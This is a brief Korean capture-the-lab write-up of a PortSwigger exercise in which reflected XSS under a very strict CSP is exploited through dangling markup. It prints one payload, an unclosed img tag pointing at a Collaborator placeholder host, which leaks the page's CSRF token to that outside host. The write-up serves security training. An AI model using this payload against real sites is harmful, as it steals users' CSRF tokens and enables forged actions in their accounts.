# 매우 엄격한 CSP로 보호된 Reflected XSS: dangling markup 공격

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-very-strict-csp-with-dangling-markup-attack)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

매우 엄격한 CSP라 스크립트 실행 불가. dangling markup으로 CSRF 토큰을 유출.

## 풀이

닫히지 않은 태그로 이후 토큰까지 외부로 전송되게 한다.

```
"><img src='https://COLLABORATOR?x=
```

토큰이 이미지 URL 뒤에 붙어 Collaborator로 전송.

## 포인트

- 스크립트를 못 돌릴 때 마크업만으로 데이터 유출. 일부 브라우저는 dangling markup을 차단함.
